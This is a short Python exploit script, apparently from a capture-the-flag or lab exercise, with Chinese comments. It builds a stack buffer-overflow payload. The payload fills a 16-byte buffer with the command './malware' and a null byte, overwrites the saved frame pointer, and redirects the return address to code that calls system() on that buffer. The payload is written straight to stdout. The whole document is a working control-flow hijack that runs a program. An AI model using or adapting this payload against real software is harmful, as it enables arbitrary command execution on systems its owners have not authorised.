#!/usr/bin/env python3
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

cmd = b"./malware"

# 缓冲区：命令 + '\0' 截断 + 填满 16 字节
buf = cmd + b"\x00" + b"A" * (16 - len(cmd) - 1)
# 覆盖 saved rbp
saved_rbp = b"B" * 8
# 覆盖返回地址：跳到 eval 内 "mov edi,command_buf; call system" 处
ret_addr = p64(0x401a6b)

payload = buf + saved_rbp + ret_addr

sys.stdout.buffer.write(payload)
